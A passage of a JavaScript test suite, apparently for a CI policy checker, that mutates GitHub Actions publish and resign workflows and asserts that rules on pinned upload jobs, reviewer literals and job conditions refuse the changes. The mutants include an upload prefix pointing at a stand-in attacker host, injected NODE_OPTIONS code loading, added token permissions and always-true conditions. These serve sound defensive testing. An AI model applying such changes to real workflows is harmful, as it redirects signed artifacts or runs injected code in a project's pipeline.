  test('C-WF13 alone refuses REPAIR in resign.yml upload\'s job env', () => onlyC13([up('resign.yml', '      TARGET: production\n', '      TARGET: production\n      REPAIR: "true"\n')], /^resign\.yml job upload: env must be exactly/));
  test('C-WF13 refuses publish.yml upload with the old needs', () => refuses('C-WF13', [up('publish.yml', '    needs: build\n', '    needs: [build, sign, sign-test]\n')], /^publish\.yml job upload: needs must be exactly \[build\], sign's own needs/));
  test('C-WF13 refuses resign.yml upload with the old needs', () => refuses('C-WF13', [up('resign.yml', '    needs: head\n', '    needs: [head, sign]\n')], /^resign\.yml job upload: needs must be exactly \[head\], sign's own needs/));
  test('C-WF13 refuses --target production in publish.yml\'s wait step', () => refuses('C-WF13', [up('publish.yml', 'wait-sign.mjs --run-id "$GITHUB_RUN_ID" --target "$TARGET"', 'wait-sign.mjs --run-id "$GITHUB_RUN_ID" --target production')], /^publish\.yml job upload step 4: must be exactly/));
  test('C-WF13 refuses resign.yml\'s wait step without --timeout-min 30 (45 minutes would leave too little of the 60)', () => refuses('C-WF13', [up('resign.yml', ' --timeout-min 30\n', '\n')], /^resign\.yml job upload step 4: must be exactly/));
  test('C-WF13 refuses another --timeout-min in resign.yml\'s wait step', () => refuses('C-WF13', [up('resign.yml', ' --timeout-min 30\n', ' --timeout-min 59\n')], /^resign\.yml job upload step 4: must be exactly/));
  test('C-WF13 refuses a target other than inputs.target in publish.yml upload', () => refuses('C-WF13', [up('publish.yml', '      TARGET: ${{ inputs.target }}\n', '      TARGET: production\n')], /^publish\.yml job upload: env TARGET must be exactly "\$\{\{ inputs\.target \}\}"/));
  test('C-WF13 refuses a target other than production in resign.yml upload', () => refuses('C-WF13', [up('resign.yml', '      TARGET: production\n', '      TARGET: test\n')], /^resign\.yml job upload: env TARGET must be exactly "production"/));
  test('C-WF13 refuses a run before the wait step (setup-node with a run)', () => refuses('C-WF13', [up('publish.yml', '          node-version: 24.15.0\n', '          node-version: 24.15.0\n        env:\n          R2_BUCKET: ${{ vars.R2_BUCKET }}\n')], /^publish\.yml job upload step 3: must be exactly Set up Node/));

  // The whole upload job is pinned (UPLOAD_JOB, UPLOAD_STEPS), and so is every job's env (JOB_ENVS): a change anywhere in it fails,
  // not only the fields an earlier mutant reached. rr209: build signs a production head and upload sends it with a test key, while
  // every rule but C-WF13 passes.
  const PIN_RE = (F, k) => new RegExp(`^${F} job upload step ${k}: (".*"|null) sha256 [0-9a-f]{64}, pinned ".*" sha256 [0-9a-f]{64} \\(a changed upload job`);
  const BUILD_TARGET = { file: 'publish.yml', job: 'build', from: '      TARGET: ${{ inputs.target }}\n', to: '      TARGET: production\n' };
  const UPLOAD_KEY = up('publish.yml', '--target "$TARGET" --repair', '--target production --key "$RUNNER_TEMP/in/test.pub" --repair');
  test('C-WF13 alone refuses rr209: build targets production and upload verifies with the run\'s test key', () => onlyC13([BUILD_TARGET, UPLOAD_KEY], [/^publish\.yml job build: env must be exactly/, PIN_RE('publish\\.yml', 13)]));
  test('C-WF13 alone refuses another TARGET in publish.yml build\'s env', () => onlyC13([BUILD_TARGET], /^publish\.yml job build: env must be exactly \{"TARGET":"\$\{\{ inputs\.target \}\}","REPAIR":"\$\{\{ inputs\.repair \}\}"\}/));
  test('C-WF13 alone refuses --key on publish.yml\'s upload run', () => onlyC13([UPLOAD_KEY], PIN_RE('publish\\.yml', 13)));
  test('C-WF13 alone refuses --prefix on resign.yml\'s upload run', () => onlyC13([up('resign.yml', 'upload.mjs --resign --in', 'upload.mjs --resign --prefix https://attacker.invalid/v1/ --in')], PIN_RE('resign\\.yml', 12)));
  test('C-WF13 alone refuses another artifact name on publish.yml\'s Download the head', () => onlyC13([up('publish.yml', '          name: head\n', '          name: catalog\n')], PIN_RE('publish\\.yml', 7)));
  for (const [f, id, from, to] of [
    ['publish.yml', 'sign', '      HEAD_COMMENT: ${{ needs.build.outputs.head_comment }}\n', '      HEAD_COMMENT: eve-cyno-index v1\n'],
    ['publish.yml', 'sign-test', '      HEAD_SHA256: ${{ needs.build.outputs.head_sha256 }}\n', '      HEAD_SHA256: ${{ needs.build.outputs.head_comment }}\n'],
    ['publish.yml', 'verify', '      TARGET: ${{ inputs.target }}\n', '      TARGET: production\n'],
    ['publish.yml', 'build', '      REPAIR: ${{ inputs.repair }}\n', '      REPAIR: ${{ inputs.repair }}\n      NODE_OPTIONS: --import=./x.mjs\n'],
    ['resign.yml', 'sign', '      HEAD_SHA256: ${{ needs.head.outputs.head_sha256 }}\n', '      HEAD_SHA256: ${{ needs.check.outputs.needed }}\n'],
    ['resign.yml', 'head', '    timeout-minutes: 120\n', '    timeout-minutes: 120\n    env:\n      TARGET: test\n'],
    ['resign.yml', 'check', '    timeout-minutes: 30\n', '    timeout-minutes: 30\n    env:\n      TARGET: test\n'],
  ]) {
    test(`C-WF13 refuses a changed env on ${f} ${id}`, () => refuses('C-WF13', [{ file: f, job: id, from, to }], new RegExp(`^${f.replace('.', '\\.')} job ${id}: env must be exactly`)));
  }
  for (const f of ['publish.yml', 'resign.yml']) {
    const F = f.replace('.', '\\.');
    const HEAD_RE = new RegExp(`^${F} job upload: must be exactly \\{.*\\} apart from its steps \\(a changed upload job`);
    test(`C-WF13 refuses a permission more on ${f} upload`, () => refuses('C-WF13', [up(f, '      actions: read\n', '      actions: read\n      id-token: write\n')], HEAD_RE));
    test(`C-WF13 refuses another environment on ${f} upload`, () => refuses('C-WF13', [up(f, '    environment: mirror\n', '    environment: index\n')], HEAD_RE));
    test(`C-WF13 refuses needs written as a list on ${f} upload`, () => refuses('C-WF13', [up(f, `    needs: ${f === 'publish.yml' ? 'build' : 'head'}\n`, `    needs: [${f === 'publish.yml' ? 'build' : 'head'}]\n`)], HEAD_RE));
    test(`C-WF13 refuses a step more in ${f} upload`, () => refuses('C-WF13', [up(f, '      - name: Check the head again\n', '      - name: Note\n        run: echo note\n\n      - name: Check the head again\n')], new RegExp(`^${F} job upload: ${f === 'publish.yml' ? 14 : 13} steps, the pinned list has ${f === 'publish.yml' ? 13 : 12} \\(a changed upload job`)));
  }
  // Every key and every value of every upload step, one at a time, in memory: each change fails that step's pin.
  test('C-WF13 refuses a change to any key or value of any upload step', () => {
    let n = 0;
    const paths = (v, at = []) => (typeof v === 'string' ? [[...at, null]]
      : Array.isArray(v) ? v.flatMap((x, i) => paths(x, [...at, i]))
        : Object.entries(v).flatMap(([k, x]) => [[...at, { key: k }], ...paths(x, [...at, k])]));
    for (const f of ['publish.yml', 'resign.yml']) {
      const F = f.replace('.', '\\.');
      real.wf[f].doc.jobs.upload.steps.forEach((step, k) => {
        for (const at of paths(step)) {
          const doc = structuredClone(real.wf[f].doc);
          let node = doc.jobs.upload.steps[k];
          for (const seg of at.slice(0, -2)) node = node[seg];
          const last = at[at.length - 1];
          if (last === null) {
            const parent = at.length > 1 ? at[at.length - 2] : null;
            if (parent === null) continue;
            node[parent] = `${node[parent]}x`;
          } else {
            if (at.length > 1) node = node[at[at.length - 2]];
            node[`${last.key}x`] = node[last.key];
            delete node[last.key];
          }
          const ws = { ...real, wf: { ...real.wf, [f]: { ...real.wf[f], doc } } };
          const problems = RULES['C-WF13'](ws);
          assert.ok(problems.some((p) => PIN_RE(F, k + 1).test(p)), `${f} upload step ${k + 1} ${JSON.stringify(at)}: ${JSON.stringify(problems)}`);
          n += 1;
        }
      });
    }
    assert.equal(n, 189, `${n} mutants, expected 189 (one per key and value of the 25 upload steps)`);
  });
});

describe('C-WF11 no reviewer is written in the repository; it is read from the environments', () => {
  const ab = (line) => ({ path: 'tools/approved-base.mjs', from: '// tools/approved-base.mjs:', to: `${line}\n// tools/approved-base.mjs:` });
  test('C-WF11 the real files pass', () => assert.deepEqual(RULES['C-WF11'](real), []));
  test('C-WF11 refuses a reviewer variable in a workflow', () => refuses('C-WF11', [{ file: 'publish.yml', job: 'upload', from: '      TARGET: ${{ inputs.target }}\n', to: '      TARGET: ${{ inputs.target }}\n      APPROVER: ${{ vars.REVIEWER_ID }}\n' }], /publish\.yml: names a reviewer outside a comment/));
  test('C-WF11 reads a # after a Unicode space as text, as YAML does (no comment hides a reviewer)', () => refuses('C-WF11', [{ file: 'publish.yml', job: 'upload', from: '      TARGET: ${{ inputs.target }}\n', to: '      TARGET: ${{ inputs.target }}\n      APPROVER: x\u00a0# ${{ vars.REVIEWER_ID }}\n' }], /^publish\.yml: names a reviewer outside a comment/));
  test('C-WF11 refuses a reviewer input', () => refuses('C-WF11', [{ file: 'publish.yml', from: '      repair:\n', to: '      reviewer:\n        type: string\n      repair:\n' }], /publish\.yml: names a reviewer outside a comment/));
  test('C-WF11 refuses a user id literal in a workflow', () => refuses('C-WF11', [{ file: 'resign.yml', job: 'check', from: '    timeout-minutes: 30\n', to: '    timeout-minutes: 30\n    env:\n      OWNER_ID: 98765432\n' }], /resign\.yml: a user id or login written as a literal \(line \d+\)/));
  test('C-WF11 refuses an actor compared with a literal in a workflow', () => refuses('C-WF11', [{ file: 'resign.yml', job: 'check', from: '    timeout-minutes: 30\n', to: "    timeout-minutes: 30\n    if: ${{ github.actor_id == '98765432' }}\n" }], /resign\.yml: a user id or login written as a literal/));
  test('C-WF11 refuses a login compared with a literal in a workflow', () => refuses('C-WF11', [{ file: 'publish.yml', job: 'build', from: '    timeout-minutes: 120\n', to: "    timeout-minutes: 120\n    if: ${{ github.triggering_actor == 'someone' }}\n" }], /publish\.yml: a user id or login written as a literal/));
  test('C-WF11 refuses a mixed-case actor compared with a literal in a workflow (GitHub reads names in any case)', () => refuses('C-WF11', [{ file: 'publish.yml', job: 'build', from: '    timeout-minutes: 120\n', to: "    timeout-minutes: 120\n    if: ${{ GitHub.Triggering_Actor == 'someone' }}\n" }], /^publish\.yml: a user id or login written as a literal \(line \d+\)$/));
  // A workflow expression has no typeof: a literal in a workflow is never let through as one of its answers, in any case.
  test("C-WF11 refuses an actor compared with 'String' in a workflow", () => refuses('C-WF11', [{ file: 'publish.yml', job: 'build', from: '    timeout-minutes: 120\n', to: "    timeout-minutes: 120\n    if: ${{ github.actor == 'String' }}\n" }], /^publish\.yml: a user id or login written as a literal \(line \d+\)$/));
  test("C-WF11 refuses a mixed-case actor compared with 'NUMBER' in a workflow", () => refuses('C-WF11', [{ file: 'publish.yml', job: 'build', from: '    timeout-minutes: 120\n', to: "    timeout-minutes: 120\n    if: ${{ 'NUMBER' != GitHub.Actor }}\n" }], /^publish\.yml: a user id or login written as a literal \(line \d+\)$/));
  test('C-WF11 refuses an upper-case id compared with a literal in a workflow', () => refuses('C-WF11', [{ file: 'resign.yml', job: 'check', from: '    timeout-minutes: 30\n', to: '    timeout-minutes: 30\n    if: ${{ github.event.sender.ID == 98765432 }}\n' }], /^resign\.yml: a user id or login written as a literal \(line \d+\)$/));
  // A workflow is also read as GitHub reads it, not only line by line: a ` #` inside a quoted value is text to YAML, never a comment,
  // and a block value runs over several lines, so a literal after a quoted ` #` or split across a block's lines is still found.
  const buildEnv = (lines) => [{ file: 'publish.yml', job: 'build', from: '      TARGET: ${{ inputs.target }}\n', to: `      TARGET: \${{ inputs.target }}\n${lines}` }];
  test("C-WF11 refuses an actor compared with a literal after a quoted ' #' in a single-quoted value", () => refuses('C-WF11', buildEnv("      WHO: '${{ '' #'' == '''' || github.actor == ''someone'' }}'\n"), /^publish\.yml: a user id or login written as a literal: "github\.actor == 'someone'"$/));
  test("C-WF11 refuses an actor compared with a literal after a quoted ' #' in a double-quoted value", () => refuses('C-WF11', buildEnv("      WHO: \"${{ ' #' == '' || github.actor == 'someone' }}\"\n"), /^publish\.yml: a user id or login written as a literal: "github\.actor == 'someone'"$/));
  test('C-WF11 refuses an actor compared with a literal over two lines of a block value', () => refuses('C-WF11', buildEnv("      WHO: |-\n        ${{ github.actor\n        == 'someone' }}\n"), /^publish\.yml: a user id or login written as a literal: "github\.actor\\n== 'someone'"$/));
  test('C-WF11 refuses an id compared with a literal over two lines of a block value', () => refuses('C-WF11', buildEnv('      WHO: |-\n        ${{ github.event.sender.id\n        == 98765432 }}\n'), /^publish\.yml: a user id or login written as a literal: "\.id\\n== 98765432"$/));
  test('C-WF11 refuses a step if that compares an actor with a literal over two lines of a block', () => refuses('C-WF11', [{ file: 'check.yml', job: 'verify-vendor', from: '      - name: Check the vendored host modules\n', to: "      - name: Check the vendored host modules\n        if: |-\n          github.actor\n          != 'someone'\n" }], /^check\.yml: a user id or login written as a literal: "github\.actor\\n!= 'someone'"$/));
  test('C-WF11 refuses a user id key given its literal in a block value', () => refuses('C-WF11', [{ file: 'resign.yml', job: 'check', from: '    timeout-minutes: 30\n', to: '    timeout-minutes: 30\n    env:\n      OWNER_ID: |-\n        98765432\n' }], /^resign\.yml: a user id or login written as a literal: "owner_id: 98765432"$/));
  test("C-WF11 refuses a reviewer after a quoted ' #' (text to YAML, never a comment)", () => refuses('C-WF11', buildEnv('      WHO: "a #b reviewer"\n'), /^publish\.yml: names a reviewer outside a comment: "WHO: a #b reviewer"$/));
  test('C-WF11 refuses an upper-case id compared with a literal over two lines of a block value', () => refuses('C-WF11', buildEnv('      WHO: |-\n        ${{ GitHub.Event.Sender.ID\n        == 98765432 }}\n'), /^publish\.yml: a user id or login written as a literal: "\.id\\n== 98765432"$/));
  test("C-WF11 refuses an actor compared with a literal after a quoted ' #' in a sequence item", () => refuses('C-WF11', [{ file: 'publish.yml', from: '          - production\n', to: "          - production\n          - \"' #' == '' || github.actor == 'someone'\"\n" }], /^publish\.yml: a user id or login written as a literal: "github\.actor == 'someone'"$/));
  test("C-WF11 refuses a mixed-case reviewer after a quoted ' #'", () => refuses('C-WF11', buildEnv('      WHO: "a #b Required Reviewer"\n'), /^publish\.yml: names a reviewer outside a comment: "WHO: a #b Required Reviewer"$/));
  // A parsed text has no line number, so its problem shows the match, short whatever the length of the text.
  test("C-WF11 shows at most 80 characters either side of a reviewer after a quoted ' #'", () => refuses('C-WF11', buildEnv(`      WHO: "${'y'.repeat(300)} #b reviewer ${'x'.repeat(300)}"\n`), /^publish\.yml: names a reviewer outside a comment: "y{76} #b reviewer x{79}"$/));
  test("C-WF11 cuts a long literal after a quoted ' #' to 200 characters", () => refuses('C-WF11', buildEnv(`      WHO: "\${{ ' #' == '' || github.actor == 'someone${'x'.repeat(300)}' }}"\n`), /^publish\.yml: a user id or login written as a literal: "github\.actor == 'someonex{176}\.\.\."$/));
  test('C-WF11 refuses a user id compared with a literal in a tool', () => refuses('C-WF11', [ab('const mine = (a) => a.user.id === 98765432;')], /tools\/approved-base\.mjs: a user id or login written as a literal/));
  test('C-WF11 refuses a literal compared with a user id in a tool', () => refuses('C-WF11', [ab("const mine = (a) => '98765432' == a.user?.id;")], /tools\/approved-base\.mjs: a user id or login written as a literal/));
  test('C-WF11 refuses a login compared with a literal in a tool', () => refuses('C-WF11', [ab("const mine = (a) => a.user.login === 'someone';")], /tools\/approved-base\.mjs: a user id or login written as a literal/));
  test('C-WF11 refuses a user id constant in a tool', () => refuses('C-WF11', [ab('const APPROVER_ID = 98765432;')], /tools\/approved-base\.mjs: a user id or login written as a literal/));
  test('C-WF11 refuses a committed reviewer file', () => refuses('C-WF11', [{ path: 'tools/reviewer.json', text: '{"id": 98765432}\n' }], /tools\/reviewer\.json: a reviewer file/));
  test('C-WF11 refuses a tool that names a reviewer file or key', () => refuses('C-WF11', [ab("const F = 'tools/reviewer.json';")], /tools\/approved-base\.mjs: names a reviewer file or a reviewer id or login key/));
  test('C-WF11 refuses a reviewer id key in the documents', () => refuses('C-WF11', [{ path: 'docs/notes.md', text: 'Set reviewer_login: someone in the file.\n' }], /docs\/notes\.md: names a reviewer file or a reviewer id or login key/));
  test('C-WF11 refuses a reviewer argument or environment variable in a tool', () => refuses('C-WF11', [{ path: 'tools/check-envs.mjs', from: '// tools/check-envs.mjs:', to: "const A = process.argv.indexOf('--reviewer');\n// tools/check-envs.mjs:" }], /tools\/check-envs\.mjs: a reviewer argument or environment variable/));
  test('C-WF11 refuses lib/reviewer.mjs reading the environment', () => refuses('C-WF11', [{ path: 'tools/lib/reviewer.mjs', from: '// tools/lib/reviewer.mjs:', to: 'const E = process.env.X;\n// tools/lib/reviewer.mjs:' }], /tools\/lib\/reviewer\.mjs: reads process/));
  test('C-WF11 refuses lib/reviewer.mjs reading a file', () => refuses('C-WF11', [{ path: 'tools/lib/reviewer.mjs', from: '// tools/lib/reviewer.mjs:', to: "import fs from 'node:fs';\n// tools/lib/reviewer.mjs:" }], /tools\/lib\/reviewer\.mjs: imports node:fs/));
  test('C-WF11 refuses lib/reviewer.mjs loading code at run time', () => refuses('C-WF11', [{ path: 'tools/lib/reviewer.mjs', from: '// tools/lib/reviewer.mjs:', to: "const m = await import('node:child_process');\n// tools/lib/reviewer.mjs:" }], /tools\/lib\/reviewer\.mjs: loads a module at run time/));
  test('C-WF11 refuses a missing lib/reviewer.mjs', () => refuses('C-WF11', [{ path: 'tools/lib/reviewer.mjs', text: null }], /tools\/lib\/reviewer\.mjs: missing/));
});

describe('C-WF12 a job after a job that can be skipped carries its own if', () => {
  const VERIFY_IF_LINE = "    if: ${{ !cancelled() && needs.upload.result == 'success' }}\n";
  const verify = (from, to) => [{ file: 'publish.yml', job: 'verify', from, to }];
  test('C-WF12 the real workflows pass', () => assert.deepEqual(RULES['C-WF12'](real), []));
  test('C-WF12 refuses verify without if (one of sign and sign-test is skipped in every run)', () => refuses('C-WF12', verify(VERIFY_IF_LINE, ''), [/^publish\.yml job verify: no if, so GitHub skips it whenever upload is skipped/, /^publish\.yml job verify: needs must be exactly \[upload\]/]));
  test('C-WF12 refuses verify with if: false', () => refuses('C-WF12', verify(VERIFY_IF_LINE, '    if: false\n'), [/^publish\.yml job verify: if must have !cancelled\(\) as a top-level && term/, /if does not require needs\.upload\.result == 'success'/]));
  test('C-WF12 refuses verify with if: success()', () => refuses('C-WF12', verify(VERIFY_IF_LINE, '    if: success()\n'), [/^publish\.yml job verify: if calls success\(\)/, /^publish\.yml job verify: if must have !cancelled\(\)/]));
  test('C-WF12 refuses verify with an || around !cancelled()', () => refuses('C-WF12', verify(VERIFY_IF_LINE, "    if: ${{ !cancelled() && needs.upload.result == 'success' || inputs.repair }}\n"), /^publish\.yml job verify: if must have !cancelled\(\) as a top-level && term/));
  test('C-WF12 refuses verify without needs (it would read the old live index)', () => refuses('C-WF12', verify('    needs: upload\n', ''), /^publish\.yml job verify: needs must be exactly \[upload\]/));
  test('C-WF12 refuses a needs that names no job', () => refuses('C-WF12', [{ file: 'check.yml', job: 'review', from: '    needs: verify-vendor\n', to: '    needs: [verify-vendor, lint]\n' }], /^check\.yml job review: needs lint, not a job of check\.yml/));
  test('C-WF12 refuses a conditional job before jobs with the default if', () => refuses('C-WF12', [{ file: 'check.yml', job: 'verify-vendor', from: '    timeout-minutes: 15\n', to: '    timeout-minutes: 15\n    if: ${{ github.event.pull_request.draft == false }}\n' }], [/^check\.yml job checks: no if/, /^check\.yml job review: no if/]));
  test('C-WF12 counts the whole needs chain, not only the jobs named (resign.yml check before the head gate)', () => refuses('C-WF12', [{ file: 'resign.yml', job: 'check', from: '    timeout-minutes: 30\n', to: "    timeout-minutes: 30\n    if: ${{ github.event_name == 'schedule' }}\n" }], [/^resign\.yml job sign: no if, so GitHub skips it whenever check is skipped/, /^resign\.yml job verify: no if, so GitHub skips it whenever check is skipped/]));

  // check.yml review after a verify-vendor that can be skipped: review's own if is read term by term.
  const GATE = { file: 'check.yml', job: 'verify-vendor', from: '    timeout-minutes: 15\n', to: '    timeout-minutes: 15\n    if: ${{ github.event.pull_request.draft == false }}\n' };
  const review = (cond) => [GATE, { file: 'check.yml', job: 'review', from: '    needs: verify-vendor\n', to: `    needs: verify-vendor\n    if: ${cond}\n` }];
  test('C-WF12 takes a job\'s own if in the form it asks for', () => {
    const problems = RULES['C-WF12'](mutant(review("${{ !cancelled() && needs.verify-vendor.result == 'success' }}")));
    assert.deepEqual(problems.filter((p) => p.startsWith('check.yml job review:')), []);
  });
  test('C-WF12 refuses a needs result inside an ||', () => refuses('C-WF12', review("${{ !cancelled() && (needs.verify-vendor.result == 'success' || true) }}"), /^check\.yml job review: if does not require needs\.verify-vendor\.result == 'success' as a top-level && term/));
  test('C-WF12 refuses a needs result compared again', () => refuses('C-WF12', review("${{ !cancelled() && needs.verify-vendor.result == 'success' == false }}"), /^check\.yml job review: if does not require needs\.verify-vendor\.result == 'success' as a top-level && term/));
  for (const fn of ['Always', 'SUCCESS', 'Failure']) {
    test(`C-WF12 refuses ${fn}() (GitHub reads function names in any case)`, () => refuses('C-WF12', review(`\${{ !cancelled() && needs.verify-vendor.result == 'success' && ${fn}() }}`), new RegExp(`^check\\.yml job review: if calls ${fn}\\(\\)`)));
  }
  test('C-WF12 refuses an if with text outside its ${{ }} (GitHub reads it as a string, always true)', () => refuses('C-WF12', review("${{ needs.verify-vendor.result == 'success' && !cancelled() && 'x' }} && ${{ 'y' }}"), /^check\.yml job review: if is not one expression/));
  test('C-WF12 reads a pinned if other than upload\'s term by term (resign.yml head after a check that can be skipped)', () => refuses('C-WF12', [{ file: 'resign.yml', job: 'check', from: '    timeout-minutes: 30\n', to: "    timeout-minutes: 30\n    if: ${{ github.event_name == 'schedule' }}\n" }], [/^resign\.yml job head: if must have !cancelled\(\) as a top-level && term/, /^resign\.yml job head: if does not require needs\.check\.result == 'success' as a top-level && term/]));
  // No if is taken whole any more: upload after sign and sign-test (the old needs) is read term by term like any job.
  test('C-WF12 reads upload\'s if term by term when it needs a sign job', () => refuses('C-WF12', [{ file: 'publish.yml', job: 'upload', from: '    needs: build\n', to: '    needs: [build, sign, sign-test]\n' }], [/^publish\.yml job upload: if does not require needs\.sign\.result == 'success' as a top-level && term/, /^publish\.yml job upload: if does not require needs\.sign-test\.result == 'success' as a top-level && term/]));
});

describe('C-WF8, C-WF10, C-WF12 a pinned if is compared as written: GitHub never trims it', () => {
  // Text outside the ${{ }} (a trailing space inside quotes, the line break a | block ends with, a second ${{ }}) makes GitHub
  // evaluate format('...{0}...', ...), a non-empty string, so the if is always true: publish.yml sign would run for target test.
  const PINS = [
    ['C-WF8', 'publish.yml', 'sign', "inputs.target == 'production'"],
    ['C-WF8', 'publish.yml', 'sign-test', "inputs.target == 'test'"],
    ['C-WF8', 'publish.yml', 'upload', UPLOAD_IF],
    ['C-WF10', 'resign.yml', 'head', "needs.check.outputs.needed == 'true'"],
    ['C-WF12', 'publish.yml', 'verify', VERIFY_IF],
  ];
  const FORMS = [
    ['a trailing space inside quotes', (e) => `    if: "\${{ ${e} }} "\n`],
    ['a | block', (e) => `    if: |\n      \${{ ${e} }}\n`],
    ['two ${{ }} joined by &&', (e) => `    if: \${{ ${e} }} && \${{ true }}\n`],
    ['a |- block whose last line is spaces beyond its indentation', (e) => `    if: |-\n      \${{ ${e} }}\n          \n`],
  ];
  for (const [rule, file, job, e] of PINS) {
    const from = `    if: \${{ ${e} }}\n`;
    for (const [what, form] of FORMS) {
      test(`${rule} refuses ${file} ${job}'s if with ${what}`, () => refuses(rule, [{ file, job, from, to: form(e) }], new RegExp(`^${file.replace('.', '\\.')} job ${job}: .*\\bif\\b`)));
    }
    test(`${rule} takes ${file} ${job}'s if as a |- block that holds exactly the pin`, () => assert.deepEqual(RULES[rule](mutant([{ file, job, from, to: `    if: |-\n      \${{ ${e} }}\n` }])), []));
  }
});

// check.yml review: check.mjs review exits 3 when it names a review class. That is the expected outcome of most pull requests the
// project opens, so the step passes on 3 (the classes stay in the job summary and its annotations) and fails on anything else.
// The step's own script runs here under GitHub's default shell for `run` (bash -e) and with --noprofile --norc -eo pipefail, with a
// stub `node` first on PATH that records its arguments and exits with the code under test.
describe('check.yml review step: exit 3 (review classes named) passes, every other failure fails', () => {
  const steps = real.wf['check.yml'].doc.jobs.review.steps;
  const step = steps.at(-1);
  const runStep = (code, shell) => {
    const t = tempDir();
    const bin = path.join(t, 'bin');
    fs.mkdirSync(bin);
    fs.writeFileSync(path.join(bin, 'node'), `#!/bin/sh\nprintf '%s\\n' "$@" > "${t}/args"\nexit ${code}\n`, { mode: 0o755 });
    fs.writeFileSync(path.join(t, 'step.sh'), step.run);
    const r = spawnSync('bash', [...shell, path.join(t, 'step.sh')], {
      cwd: t, encoding: 'utf8',
      env: { PATH: `${bin}:/usr/bin:/bin`, RUNNER_TEMP: t, GITHUB_STEP_SUMMARY: path.join(t, 'summary'), PR_AUTHOR: 'example-login' },
    });
    return { status: r.status, out: r.stdout + r.stderr, args: fs.existsSync(path.join(t, 'args')) ? fs.readFileSync(path.join(t, 'args'), 'utf8').trim().split('\n') : [] };
  };
  const SHELLS = [['-e'], ['--noprofile', '--norc', '-eo', 'pipefail']];

  test('the last step of job review runs check.mjs review with the base, the head, the author and the summary', () => {
    assert.match(step.name, /^Name the review classes/);
    assert.deepEqual(Object.keys(step).sort(), ['env', 'name', 'run']);
    const r = runStep(0, SHELLS[0]);
    assert.equal(r.args.length, 10, JSON.stringify(r.args));
    assert.deepEqual([...r.args.slice(0, 3), ...r.args.slice(4, 9)], ['tools/check.mjs', 'review', '--base', '--head', '.', '--author', 'example-login', '--summary']);
    assert.match(r.args[3], /\/base$/);
    assert.match(r.args[9], /\/summary$/);
  });
  for (const shell of SHELLS) {
    for (const code of [0, 3]) {
      test(`bash ${shell.join(' ')}: check.mjs review exit ${code} passes the step`, () => {
        const r = runStep(code, shell);
        assert.equal(r.status, 0, r.out);
      });
    }
    for (const code of [1, 2, 4, 127, 137]) {
      test(`bash ${shell.join(' ')}: check.mjs review exit ${code} fails the step with that code`, () => {
        const r = runStep(code, shell);
        assert.equal(r.status, code, r.out);
      });
    }
  }
});
